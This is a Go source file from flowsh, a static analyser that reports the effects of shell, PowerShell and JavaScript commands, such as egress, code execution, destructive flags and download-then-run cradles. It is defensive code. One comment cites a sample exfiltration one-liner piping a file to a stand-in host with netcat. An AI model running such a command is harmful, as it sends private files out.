// Package analysis is the shared analysis facade behind the flowsh CLI and
// the regression harness. It is the single place that wires the frontends
// (front/bash, front/ps, front/js), the knowledge-base binder (bind) and the
// frozen core (engine) into one deterministic, serialisable report.
//
// It lives under internal/ because it is not part of the public core: the core
// (engine) must stay frontend-free (see TestCoreDoesNotImportFrontends), so the
// composition of frontends + binder + engine can only live above them.
package analysis

import (
	"encoding/json"
	"fmt"
	"runtime"
	"sort"
	"strings"
	"sync"

	"github.com/v0lka/flowsh/bind"
	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/front/bash"
	"github.com/v0lka/flowsh/front/ps"
	"github.com/v0lka/flowsh/kb"
)

const (
	// ToolName is the tool identifier stamped into every report.
	ToolName = "flowsh"
	// SchemaVersion tags the report's effect schema. It is the frozen core's
	// schema version, so a flowsh report is an engine report plus a little
	// CLI metadata.
	SchemaVersion = engine.SchemaVersion
	// ToolVersion is the semantic version of the report contract. It is bumped
	// when the shape of the CLI report changes; command-line additions that do
	// not alter the emitted document (such as --version) do not bump it. The
	// v2 contract added the additive report fields commandCalls and canonical
	// (the per-command resolution view and the effect-based canonical form for
	// signature comparison); v1 carried why, resolution, destructive and root
	// from its first public cut (see specs/contracts/report-json.md). The v3
	// contract adds the additive score fields cradleFlows and ingestFlows — the
	// network-to-code-execution and network-to-filesystem data flows — so a
	// consumer keys on the flow rather than on the co-occurrence of a NetEgress
	// and a sink (the effect IR moved to effect-ir/v2 in step, gaining the
	// optional effect-level netFlow role that carries the flow evidence).
	ToolVersion = "flowsh/v3"

	// RootArgument and RootStdin are the source-name markers stamped into
	// Report.Root when the analysed command does not come from a file: it was
	// given as the positional argument, or read from standard input.
	RootArgument = "<argument>"
	RootStdin    = "<stdin>"
)

// Lang names the command-line dialect a source is written in. The values are
// exactly the ones the CLI accepts on --lang.
type Lang string

const (
	// LangBash is GNU bash argv with -flags and --options: the default dialect.
	LangBash Lang = "bash"
	// LangPOSIX is the POSIX shell (a.k.a. sh). It reuses the bash frontend but
	// parses and executes in the POSIX dialect, so bash-only constructs (e.g.
	// [[ … ]]) are not recognised as their bash special forms.
	LangPOSIX Lang = "posix"
	// LangPowerShell is PowerShell cmdlet syntax (named/positional parameters).
	// The canonical name is "posh", matching the CLI's --lang value.
	LangPowerShell Lang = "posh"
	// LangJavaScript is the bounded JavaScript source dialect.
	LangJavaScript Lang = "js"
)

// Langs is every supported dialect, in canonical order.
var Langs = []Lang{LangBash, LangPOSIX, LangPowerShell, LangJavaScript}

// ParseLang maps a user-supplied language name onto a Lang, accepting the
// canonical spellings ("bash", "posix", "posh", "js") plus their common
// aliases, trimmed and case-insensitive.
func ParseLang(s string) (Lang, error) {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "bash", "shell":
		return LangBash, nil
	case "posix", "sh":
		return LangPOSIX, nil
	case "posh", "ps", "pwsh", "powershell":
		return LangPowerShell, nil
	case "js", "javascript", "node", "nodejs":
		return LangJavaScript, nil
	default:
		return "", fmt.Errorf("flowsh: unknown language %q (want bash|posix|posh|js)", s)
	}
}

// Report is the CLI's JSON contract: the frozen effect IR plus the composition
// score and the conservative/⊤ flags that tell a consumer whether the analysis
// could bound the input.
type Report struct {
	SchemaVersion string `json:"schemaVersion"`
	Tool          string `json:"tool"`
	ToolVersion   string `json:"toolVersion"`
	Lang          string `json:"lang"`
	Input         string `json:"input"`
	// Root names the source the input was read from: the path of the analysed
	// file, or a marker when it was not a file (RootArgument / RootStdin). It is
	// omitted when the caller did not name a source.
	Root            string                 `json:"root,omitempty"`
	Effects         []engine.Effect        `json:"effects"`
	Destructiveness engine.Destructiveness `json:"destructiveness"`
	Score           engine.Score           `json:"score"`
	Why             []engine.WhyTrace      `json:"why,omitempty"`
	Conservative    bool                   `json:"conservative"`
	Top             bool                   `json:"top"`
	Reason          string                 `json:"reason,omitempty"`
	Commands        int                    `json:"commands"`
	// Resolution summarizes calls that reached the binder.
	Resolution bind.Resolution `json:"resolution"`
	// CommandCalls records distinct calls, arguments, and resolution.
	CommandCalls []CommandCall `json:"commandCalls,omitempty"`
	// Canonical holds normalized effects and their comparison key.
	Canonical *Canonical `json:"canonical,omitempty"`
	// Destructive lists the destructive-flags entries the program's calls
	// matched, de-duplicated and sorted. It is omitted when no call matched one.
	Destructive []DestructiveFinding `json:"destructive,omitempty"`
	Notes       []string             `json:"notes,omitempty"`
}

// DestructiveFinding is one matched entry of the knowledge base's
// destructive-flags table, surfaced in the report. It mirrors the binder's
// destructive entries but is defined here so the report contract does not
// couple to the kb package.
type DestructiveFinding struct {
	// Command is the knowledge-base command the entry belongs to.
	Command string `json:"command"`
	// Spec is the parameter spec (flag/option/operand) that matched.
	Spec string `json:"spec"`
	// Class is the entry's severity class, A–E (A=None … E=Critical).
	Class string `json:"class"`
	// Reason is why the entry is destructive.
	Reason string `json:"reason"`
}

// aggregatedResolution folds the per-call Resolution objects of a program into a
// single report-level answer: the most informative resolution observed, so that
// a call that resolved through an alias, a function or to an external command is
// preferred over a bare builtin, an assignment, or an unresolved call.
type aggregatedResolution struct {
	set bool
	res bind.Resolution
}

// observe folds one call's resolution into the aggregate, keeping the
// highest-ranked kind seen (ties keep the first, so the outcome is stable).
func (a *aggregatedResolution) observe(r bind.Resolution) {
	if !a.set || resolutionRank(r.Kind) > resolutionRank(a.res.Kind) {
		a.res, a.set = r, true
	}
}

// resolution returns the aggregated resolution, or the zero value when no call
// was observed.
func (a *aggregatedResolution) resolution() bind.Resolution {
	if !a.set {
		return bind.Resolution{}
	}
	return a.res
}

// resolutionRank orders ResolveKind values by how much they tell a consumer
// about the intent behind a call: an alias/function/command name is more
// informative than a bare builtin, a bare assignment, an empty call, or ⊤.
func resolutionRank(k bind.ResolveKind) int {
	switch k {
	case bind.ResolveAlias:
		return 6
	case bind.ResolveFunction:
		return 5
	case bind.ResolveCommand:
		return 4
	case bind.ResolveBuiltin:
		return 3
	case bind.ResolveAssignment:
		return 2
	case bind.ResolveEmpty:
		return 1
	default: // ResolveUnknown and the zero kind
		return 0
	}
}

// destructiveFindings converts the binder's matched entries.
func destructiveFindings(ds []kb.Destructive) []DestructiveFinding {
	if len(ds) == 0 {
		return nil
	}
	out := make([]DestructiveFinding, len(ds))
	for i, d := range ds {
		out[i] = DestructiveFinding{Command: d.Command, Spec: d.Spec, Class: string(d.Class), Reason: d.Reason}
	}
	return out
}

// normalizeDestructive de-duplicates destructive findings by (command, spec) and
// sorts them, so the report is deterministic. It returns nil when there are
// none, so the JSON omits the field.
func normalizeDestructive(xs []DestructiveFinding) []DestructiveFinding {
	if len(xs) == 0 {
		return nil
	}
	seen := make(map[string]bool, len(xs))
	out := make([]DestructiveFinding, 0, len(xs))
	for _, x := range xs {
		key := x.Command + "|" + x.Spec
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, x)
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].Command != out[j].Command {
			return out[i].Command < out[j].Command
		}
		return out[i].Spec < out[j].Spec
	})
	return out
}

// mergeNotes concatenates the frontend and binder note streams, dropping empty
// duplicates so a note repeated by both layers appears once. It returns nil when
// there are no notes, so the JSON omits the field.
func mergeNotes(frontend, binder []string) []string {
	if len(frontend) == 0 && len(binder) == 0 {
		return nil
	}
	seen := make(map[string]bool, len(frontend)+len(binder))
	out := make([]string, 0, len(frontend)+len(binder))
	for _, group := range [][]string{frontend, binder} {
		for _, n := range group {
			if n == "" || seen[n] {
				continue
			}
			seen[n] = true
			out = append(out, n)
		}
	}
	return out
}

// Validate reports whether the report is well-formed: it carries the schema
// version, a language, and only valid effects.
func (r *Report) Validate() error {
	if r == nil {
		return fmt.Errorf("flowsh: nil report")
	}
	if r.SchemaVersion == "" {
		return fmt.Errorf("flowsh: empty schemaVersion")
	}
	if r.Lang == "" {
		return fmt.Errorf("flowsh: empty lang")
	}
	for i := range r.Effects {
		if err := r.Effects[i].Validate(); err != nil {
			return fmt.Errorf("flowsh: effects[%d]: %w", i, err)
		}
	}
	return nil
}

// Encode validates the report and returns its canonical indented JSON.
func (r *Report) Encode() ([]byte, error) {
	if err := r.Validate(); err != nil {
		return nil, err
	}
	return json.MarshalIndent(r, "", "  ")
}

// Covered reports the "no silent miss" invariant the GuardFall corpus checks:
// the analysis either produced at least one effect or degraded to ⊤. A report
// that is neither is a miss — the analyser failed to say anything about the
// command.
func (r *Report) Covered() bool {
	if r == nil {
		return false
	}
	return len(r.Effects) > 0 || r.Top || r.Conservative
}

// HasTop reports whether the report contains the ⊤ effect (CodeExec over the
// any-target scope).
func (r *Report) HasTop() bool {
	if r == nil {
		return false
	}
	for _, e := range r.Effects {
		if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
			return true
		}
	}
	return false
}

// Analyzer holds the reusable state of an analysis — the command knowledge
// base — so that analysing many commands does not pay the one-time KB load on
// every call. It is safe for concurrent use.
type Analyzer struct {
	binder *bind.Binder
}

// NewAnalyzer returns an analyser over the embedded knowledge base.
func NewAnalyzer() (*Analyzer, error) {
	b, err := bind.NewDefault()
	if err != nil {
		return nil, fmt.Errorf("flowsh: load knowledge base: %w", err)
	}
	return &Analyzer{binder: b}, nil
}

// defaultAnalyzer memoises the process-wide analyser, so repeated calls from a
// CLI script or a benchmark reuse a single loaded knowledge base.
var defaultAnalyzer = sync.OnceValues(NewAnalyzer)

// Options tunes the composition analysis. The zero value reproduces the
// historical host-default behaviour, so callers that do not care about a
// specific provider configuration can pass Options{}.
type Options struct {
	// Windows forces the PowerShell Registry provider on (true) or off (false)
	// independently of the host OS. It defaults to nil, meaning "the host's
	// GOOS decides" — registry branches are active only on a Windows host, so
	// the default is unchanged from before this option existed.
	Windows *bool

	// Root names the source the input was read from: the path of the analysed
	// file, or a marker such as RootArgument / RootStdin. It is stamped into
	// Report.Root (and used as the source name positions are reported against).
	// Empty leaves the report's root unset, as for an in-memory analysis.
	Root string

	// Vars seeds the shell's abstract state with variable bindings the host
	// knows from its own context — a session temp directory, a workspace path,
	// a run identifier — that the script text alone does not determine. Each
	// binding behaves exactly as though the script had assigned it a literal
	// value before its first statement, so a later $name read resolves to the
	// concrete value instead of degrading its word (and every path derived
	// from it) to ⊤. The zero value (nil) is identical to Analyze: nothing is
	// seeded and unknown variables stay ⊤. Only the bash/POSIX frontends
	// consume the table; the PowerShell and JavaScript paths ignore it.
	Vars map[string]string

	// JavaScript supplies offline paths; nil uses home /root.
	// Empty fields and the default cwd are unknown.
	JavaScript *JavaScriptContext
}

// JavaScriptContext holds caller-supplied POSIX paths.
type JavaScriptContext struct{ Home, Cwd string }

// psOptions resolves o into the PowerShell frontend's provider options. When
// Windows is unset it falls back to the host default (registry active only on
// Windows), which is exactly what ps.Lower does.
func (o Options) psOptions() ps.Options {
	if o.Windows != nil {
		return ps.Options{Windows: *o.Windows}
	}
	return ps.Options{Windows: runtime.GOOS == "windows"}
}

// Bool returns a pointer to v. It is a convenience for setting the tri-state
// Options.Windows field: Options{Windows: Bool(true)} forces registry semantics
// on any host.
func Bool(v bool) *bool { return &v }

// Analyze runs the full pipeline for lang over src using the process-wide
// analyser and the host-default provider configuration.
func Analyze(lang Lang, src string) (*Report, error) {
	return AnalyzeWith(lang, src, Options{})
}

// AnalyzeWith is Analyze with explicit options. It is the entry point that lets
// a caller enable a frontend provider (today, the PowerShell Registry) on a
// host where it would otherwise be inactive; the zero Options is identical to
// Analyze.
func AnalyzeWith(lang Lang, src string, opts Options) (*Report, error) {
	a, err := defaultAnalyzer()
	if err != nil {
		return nil, err
	}
	return a.AnalyzeWith(lang, src, opts), nil
}

// Analyze runs the full pipeline for lang over src with the host-default
// provider configuration.
func (a *Analyzer) Analyze(lang Lang, src string) *Report {
	return a.AnalyzeWith(lang, src, Options{})
}

// AnalyzeWith runs the full pipeline for lang over src.
// Bash uses abstract execution with the knowledge-base resolver;
// PowerShell lowers with opts; JavaScript evaluates a bounded subset.
// The pipeline is total and deterministic. Unsupported input degrades
// to top, and the returned report is never nil.
func (a *Analyzer) AnalyzeWith(lang Lang, src string, opts Options) *Report {
	switch lang {
	case LangJavaScript:
		return a.analyzeJS(src, opts)
	case LangPowerShell:
		psOpts := opts.psOptions()
		if a != nil && a.binder != nil {
			psOpts.Bun = a.bindPSBun
		}
		return analyzePS(src, psOpts, opts.Root)
	case LangPOSIX:
		return a.analyzeBash(bash.POSIX, LangPOSIX, src, opts.Root, opts.Vars)
	default:
		return a.analyzeBash(bash.Bash, LangBash, src, opts.Root, opts.Vars)
	}
}

// analyzeBash abstractly executes src as shell variant v and folds the
// aggregate effects into a report. The resolver is the knowledge-base binder;
// when the analyser holds no binder the shell's own intrinsic effects are still
// reported. lang is stamped into the report (LangBash or LangPOSIX), so it is
// kept distinct from the frontend variant v; root names the source (a file path
// or a stdin/argument marker); vars optionally seeds host-known variable
// bindings into the initial abstract state.
func (a *Analyzer) analyzeBash(v bash.Variant, lang Lang, src, root string, vars map[string]string) *Report {
	rep, _ := a.analyzeBashChild(v, lang, src, root, vars, nil, nil)
	return rep
}

// analyzeBashChild is analyzeBash for a composed child shell program: the
// child's own statements, effect fold and state, with the enclosing program's
// observed effects and prior invocations visible to the stateful gate
// conditions (bash.ExecChild) — the Bun.$ composition, whose payload runs in
// the same working directory after the JS program's own writes. It also
// returns the child's executed command log (the ExecResult's resolved
// invocations): the enclosing JavaScript analysis records it as prior spawn
// facts, so a composed Bun.$ shell extraction (tar -xf …) is visible to a
// later spawn's sink gate exactly as the `Bun.spawn(["tar",…])` and bash
// spellings of the same extraction are.
func (a *Analyzer) analyzeBashChild(v bash.Variant, lang Lang, src, root string, vars map[string]string, priorEffs []engine.Effect, priorCmds []*bash.Command) (*Report, []*bash.Command) {
	var (
		res         *bash.ExecResult
		agg         aggregatedResolution
		calls       []CommandCall
		seenCalls   = map[string]bool{}
		destructive []DestructiveFinding
		binderNotes []string
		// noResolver records that no knowledge-base binder is bound, so command
		// names cannot be resolved to their effects and the analysis is
		// necessarily incomplete for every non-intrinsic command.
		noResolver bool
		// kbDestruct is the join (max) of the destructiveness the binder
		// computed for every call. The binder already folds the matched
		// destructive-table entries' classes into it (bind.normalizeResult →
		// DestructiveClass.Severity), so this carries the KB class A–E into the
		// report. Joining it can only raise the severity derived from the
		// effects, never lower it — the D6 raise-only invariant.
		kbDestruct engine.Destructiveness
	)
	if a == nil || a.binder == nil {
		noResolver = true
		res = bash.ExecChild(v, sourceName(root, "script"), src, nil, vars, priorEffs, priorCmds)
	} else {
		b := a.binder
		res = bash.ExecChild(v, sourceName(root, "script"), src, func(cmd *bash.Command, prog *bash.Program) bash.Resolution {
			br := b.BindBash(cmd, prog)
			agg.observe(br.Resolution)
			// The resolver callback fires once per abstract execution, so a
			// loop body reaches it tens of thousands of times for one call
			// site. Keep one entry per distinct call (identity) so the view
			// stays a bounded, per-command resolution view rather than an
			// uncapped per-execution trace.
			calls = appendCall(calls, seenCalls, commandCallOf(cmd, br.Resolution))
			kbDestruct = kbDestruct.Join(br.Destructiveness)
			destructive = append(destructive, destructiveFindings(br.Destructive)...)
			binderNotes = append(binderNotes, br.Notes...)
			return bash.Resolution{Effects: br.Effects, Derivations: br.Derivations}
		}, vars, priorEffs, priorCmds)
	}

	raw := res.Effects
	// Finding 1: a read whose target the analysis could not bound, combined
	// with a network egress in the same program, means the program may ship a
	// file it cannot name (`cat $CFG | nc evil 1`). Degrade to ⊤ rather than
	// report a bounded read and an untainted egress.
	unboundedExfil := unboundedReadWithEgress(raw)
	if unboundedExfil {
		raw = append(raw, canonicalTopEffect(engine.ModeDirect))
	}
	rep := newReport(lang, src, root)
	// The download-then-run cradle crosses two commands (an ingest write and a
	// later execution), so no single frontend can assert it; assemble it here
	// from the resolved command stream after the remote-write egresses are in.
	rep.Effects = applyRemoteWriteSinks(normalizeEffects(raw))
	if len(downloadTargets(rep.Effects)) > 0 {
		// The resolved command stream is flattened and carries no control
		// operator, so recover the `||` failure-branch ranges from the source's
		// normalized AST before linking: an execution on a failure branch runs
		// precisely when the download did not succeed (Issue 38).
		branches := failureBranchRanges(v, sourceName(root, "script"), src)
		rep.Effects = applyDownloadCradles(rep.Effects, res.Cmds, res.Derivations, branches)
	}
	// No resolver is bound, so a command name cannot be mapped onto its
	// declared effects and the report is necessarily incomplete. Degrade to
	// ⊤ rather than emit a fail-open empty report (Finding 158): the flag and
	// the effect are emitted together, and the effect is added before the
	// severity and the why-trace are derived so both cover it. The guard is
	// "the program has at least one command statement": res.Cmds counts every
	// command invocation, including pure shell-state builtins such as true or
	// :, so a zero-value Analyzer{} misuse flags `true` and `rm -rf /tmp/x`
	// alike. Only a source with no command statement at all — empty input, a
	// bare assignment, or a lone redirection — is left untouched, so it is not
	// escalated.
	noResolverTop := noResolver && len(res.Cmds) > 0 && !hasCanonicalTop(rep.Effects)
	if noResolverTop {
		rep.Effects = append(rep.Effects, canonicalTopEffect(engine.ModeDirect))
	}
	// The knowledge-base destructive class joins (max) the effect-derived
	// severity, so it can only raise the report's destructiveness (D6).
	rep.Destructiveness = engine.ComputeDestructiveness(rep.Effects).Join(kbDestruct)
	rep.Why = buildWhy(rep.Effects, res.Derivations, commandFallback(bashFallbackName(res.Cmds)))
	rep.Conservative = res.Conservative || unboundedExfil
	rep.Top = res.Top
	rep.Reason = res.Reason
	if noResolver && len(res.Cmds) > 0 {
		// The ⊤ flag accompanies the ⊤ effect emitted above (Finding 158): a
		// consumer reading Top/HasTop/grade sees the degradation, and the
		// default policy decides on "unknown" (Deny) rather than on the bare
		// conservative flag (Review).
		rep.Conservative = true
		rep.Top = true
		if rep.Reason == "" {
			rep.Reason = "no effect resolver bound: command effects cannot be resolved"
		}
	}
	rep.Commands = len(res.Cmds)
	rep.Resolution = agg.resolution()
	rep.CommandCalls = calls
	rep.Destructive = normalizeDestructive(destructive)
	// The canonical form is present only when the report has effects, matching
	// its documented conditional presence (omitempty suppresses only a nil
	// pointer, so it is set conditionally here).
	if len(rep.Effects) > 0 {
		rep.Canonical = buildCanonical(rep.Effects, calls)
	}
	rep.Notes = mergeNotes(res.Notes, binderNotes)
	rep.Score = engine.ScoreEffects(rep.Effects, bashTokens(res.Cmds)...)
	// Carry the KB class severity into the score too, so the report's
	// destructiveness and composite grade agree and neither can sit below a
	// matched destructive class (raise-only, D6). Grade is the join of the
	// risk dimensions, so adding kbDestruct here is equivalent to feeding it in
	// as a destructiveness dimension.
	rep.Score.Destructiveness = rep.Score.Destructiveness.Join(kbDestruct)
	rep.Score.Grade = rep.Score.Grade.Join(kbDestruct)
	return rep, res.Cmds
}

// bindPSBun receives already resolved external argv, not shell source.
// Keep bunx distinct: the binder can resolve its runner operand.
func (a *Analyzer) bindPSBun(name string, argv []string, pos ps.Pos) *ps.Result {
	loc := engine.SourceLoc{Line: pos.Line, Col: pos.Col}
	args := make([]bind.Arg, len(argv))
	for i, word := range argv {
		if strings.ContainsRune(word, 0) {
			return nil
		}
		args[i] = bind.Arg{Value: word, Literal: true, Pos: loc}
	}
	r := a.binder.Bind(&bind.Call{
		Style: bind.StyleBash, Name: name, NameOK: true, NamePresent: true,
		Args: args, Pos: loc,
	})
	return &ps.Result{
		Effects: r.Effects, Derivations: r.Derivations, Notes: r.Notes,
		Conservative: r.Conservative, Destructiveness: r.Destructiveness,
	}
}

// analyzePS parses and lowers src as PowerShell with the given provider
// options (see Options.psOptions): LowerWith honours opts.Windows so the
// Registry branches can be enabled independently of the host OS. root names the
// source (a file path or a stdin/argument marker).
func analyzePS(src string, opts ps.Options, root string) *Report {
	prog := ps.Parse(sourceName(root, "flowsh"), src)
	res := ps.LowerWith(prog, opts)

	rep := newReport(LangPowerShell, src, root)
	rep.Effects = applyRemoteWriteSinks(normalizeEffects(res.Effects))
	// The PowerShell frontend computes its own destructive escalation (e.g.
	// Remove-Item -Recurse/-Force → Critical) into res.Destructiveness. Fold it
	// into the affect-derived severity exactly as the bash path folds kbDestruct
	// (D6, join-only): the frontend's severity can raise, never lower, the
	// report's. Without this the documented escalation never reaches the report.
	psDestruct := res.Destructiveness
	rep.Destructiveness = engine.ComputeDestructiveness(rep.Effects).Join(psDestruct)
	rep.Why = buildWhy(rep.Effects, res.Derivations, commandFallback(psFallbackName(prog)))
	rep.Conservative = res.Conservative
	rep.Top = prog.Top
	rep.Reason = prog.Reason
	rep.Commands = psCommandCount(prog)
	// De-duplicate the frontend notes as the bash path does, so a note repeated
	// by the PowerShell lowerer appears once (search A24: the two paths must
	// agree).
	rep.Notes = mergeNotes(res.Notes, nil)
	rep.Score = engine.ScoreEffects(rep.Effects, psTokens(prog)...)
	rep.Score.Destructiveness = rep.Score.Destructiveness.Join(psDestruct)
	rep.Score.Grade = rep.Score.Grade.Join(psDestruct)
	// PowerShell records no command calls, including for external Bun.
	// The canonical form derives from effects alone: no staging folds,
	// only the target-shape normalization. It is present only when the report
	// has effects, matching its documented conditional presence.
	if len(rep.Effects) > 0 {
		rep.Canonical = buildCanonical(rep.Effects, nil)
	}
	return rep
}

// newReport builds the report skeleton common to every dialect. root names the
// source the input came from (a file path or a stdin/argument marker); it is
// omitted when empty.
func newReport(lang Lang, src, root string) *Report {
	return &Report{
		SchemaVersion: SchemaVersion,
		Tool:          ToolName,
		ToolVersion:   ToolVersion,
		Lang:          string(lang),
		Input:         src,
		Root:          root,
		Effects:       []engine.Effect{},
	}
}

// sourceName uses the caller's root or the dialect default:
// "script" for Bash and JavaScript, "flowsh" for PowerShell.
func sourceName(root, def string) string {
	if root == "" {
		return def
	}
	return root
}

// normalizeEffects merges effects by (kind, mode) and sorts them into the core's
// canonical order. The result is never nil, so the JSON carries [] not null.
func normalizeEffects(effs []engine.Effect) []engine.Effect {
	rep := engine.NewReport()
	rep.Effects = effs
	rep.Normalize()
	if rep.Effects == nil {
		rep.Effects = []engine.Effect{}
	}
	return rep.Effects
}

// canonicalTopEffect returns the one ⊤ shape SECURITY.md permits: CodeExec over
// the any-target scope. mode is preserved because it records whether the
// construct reached the effect directly or through an indirection, which the
// severity model keys on.
func canonicalTopEffect(mode engine.EffectMode) engine.Effect {
	return engine.Effect{
		Kind:       engine.KindCodeExec,
		Target:     engine.ScopeTop(),
		Mode:       mode,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: false,
	}
}

// hasCanonicalTop reports whether effs carries the canonical ⊤ effect
// (CodeExec over the any-target scope).
func hasCanonicalTop(effs []engine.Effect) bool {
	for _, e := range effs {
		if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
			return true
		}
	}
	return false
}

// unboundedReadWithEgress reports whether the effect set combines a read whose
// target is the any-target scope with at least one network egress. The program
// may then exfiltrate a file it cannot name; the report must degrade to ⊤
// instead of reporting a bounded read and an untainted egress (Finding 1).
func unboundedReadWithEgress(effs []engine.Effect) bool {
	readTop, egress := false, false
	for _, e := range effs {
		switch e.Kind {
		case engine.KindFSRead:
			if e.Target.IsTop() {
				readTop = true
			}
		case engine.KindNetEgress:
			if !e.Target.IsBottom() {
				egress = true
			}
		}
	}
	return readTop && egress
}

// ---------------------------------------------------------------------------
// Why-trace construction
// ---------------------------------------------------------------------------

// buildWhy maps the frontends' derivations onto the report's normalized effects
// and builds their why-traces. Derivations are keyed by (kind, mode) because
// normalization merges effects on exactly that pair, so a derivation recorded
// for a narrower target still explains the merged effect. Any effect left
// without a derivation is given a fallback citing the command atom, which makes
// the report's WhyGaps invariant — every non-empty effect explained by a
// concrete node/flag — hold for every input, including the ⊤ cases.
func buildWhy(effects []engine.Effect, ders []engine.Derivation, fallback engine.Atom) []engine.WhyTrace {
	if len(effects) == 0 {
		return nil
	}
	if fallback.Kind == "" {
		fallback.Kind = engine.AtomCommand
	}
	atoms := make(map[string][]engine.Atom, len(ders))
	rules := make(map[string][]string, len(ders))
	var psEgress map[string][]engine.Derivation
	for _, d := range ders {
		k := whyKey(d.Effect)
		if d.Effect.Kind == engine.KindNetEgress && len(d.Rules) == 1 && strings.HasPrefix(d.Rules[0], "ps.net.egress.") {
			// Preserve each rule with its source atoms when egresses merge.
			// Keep the legacy generic steps alongside this evidence.
			if psEgress == nil {
				psEgress = make(map[string][]engine.Derivation)
			}
			var located []engine.Atom
			for _, atom := range d.Atoms {
				if atom.Loc != nil {
					located = append(located, atom)
				}
			}
			if len(located) > 0 {
				d.Atoms = located
				psEgress[k] = append(psEgress[k], d)
			}
			continue
		}
		atoms[k] = append(atoms[k], d.Atoms...)
		rules[k] = append(rules[k], d.Rules...)
	}
	out := make([]engine.Derivation, 0, len(effects))
	for _, e := range effects {
		k := whyKey(e)
		a := dedupAtoms(atoms[k])
		rs := dedupStrings(rules[k])
		if len(a) == 0 {
			a = []engine.Atom{fallback}
			rs = []string{"effect.derive"}
		}
		out = append(out, engine.Derivation{Effect: e, Atoms: a, Rules: rs})
		for _, d := range psEgress[k] {
			d.Effect = e
			out = append(out, d)
		}
	}
	return engine.BuildWhy(out)
}

// whyKey is the (kind, mode) pair normalization merges on, the key under which
// derivations are matched to the merged effects.
func whyKey(e engine.Effect) string { return string(e.Kind) + "|" + string(e.Mode) }

// commandFallback builds the command atom used to explain an effect that arrived
// without a derivation.
func commandFallback(name string) engine.Atom {
	return engine.Atom{Kind: engine.AtomCommand, Text: name}
}

// bashFallbackName picks a representative command name for the bash fallback
// atom: the first resolved invocation, or "" when there is none.
func bashFallbackName(cmds []*bash.Command) string {
	for _, c := range cmds {
		if c != nil && c.Name != "" {
			return c.Name
		}
	}
	return ""
}

// psFallbackName picks a representative command name for the PowerShell fallback
// atom: the first lowered command, or "" when there is none.
func psFallbackName(p *ps.Program) string {
	if p == nil {
		return ""
	}
	for _, s := range p.Stmts {
		if s != nil && s.Kind == ps.KindCommand && s.Cmd != nil && s.Cmd.Name != "" {
			return s.Cmd.Name
		}
	}
	return ""
}

// atomKey identifies an atom by kind, text, and source site.
type atomKey struct {
	kind    engine.AtomKind
	text    string
	loc     engine.SourceLoc
	located bool
}

// dedupAtoms removes duplicate atoms, preserving order and
// keeping equal text at distinct source sites.
func dedupAtoms(xs []engine.Atom) []engine.Atom {
	if len(xs) == 0 {
		return nil
	}
	seen := make(map[atomKey]bool, len(xs))
	out := make([]engine.Atom, 0, len(xs))
	for _, x := range xs {
		k := atomKey{kind: x.Kind, text: x.Text}
		if x.Loc != nil {
			k.loc, k.located = *x.Loc, true
		}
		if seen[k] {
			continue
		}
		seen[k] = true
		out = append(out, x)
	}
	return out
}

// dedupStrings removes duplicate strings, preserving order.
func dedupStrings(xs []string) []string {
	if len(xs) == 0 {
		return nil
	}
	seen := make(map[string]bool, len(xs))
	out := make([]string, 0, len(xs))
	for _, x := range xs {
		if seen[x] {
			continue
		}
		seen[x] = true
		out = append(out, x)
	}
	return out
}

// bashTokens returns the resolved invocation names, de-duplicated and sorted,
// for the score's irreversibility dimension.
func bashTokens(cmds []*bash.Command) []string {
	out := make([]string, 0, len(cmds))
	for _, c := range cmds {
		if c != nil && c.Name != "" {
			out = append(out, c.Name)
		}
	}
	return dedupSorted(out)
}

// psCommandCount counts the lowered command statements.
func psCommandCount(p *ps.Program) int {
	if p == nil {
		return 0
	}
	n := 0
	for _, s := range p.Stmts {
		if s != nil && s.Kind == ps.KindCommand {
			n++
		}
	}
	return n
}

// psTokens returns the statically-known PowerShell command names.
func psTokens(p *ps.Program) []string {
	if p == nil {
		return nil
	}
	var out []string
	for _, s := range p.Stmts {
		if s == nil || s.Kind != ps.KindCommand || s.Cmd == nil {
			continue
		}
		if s.Cmd.Name != "" {
			out = append(out, s.Cmd.Name)
		}
	}
	return dedupSorted(out)
}

func dedupSorted(xs []string) []string {
	if len(xs) == 0 {
		return nil
	}
	seen := make(map[string]bool, len(xs))
	out := make([]string, 0, len(xs))
	for _, x := range xs {
		if seen[x] {
			continue
		}
		seen[x] = true
		out = append(out, x)
	}
	sort.Strings(out)
	return out
}
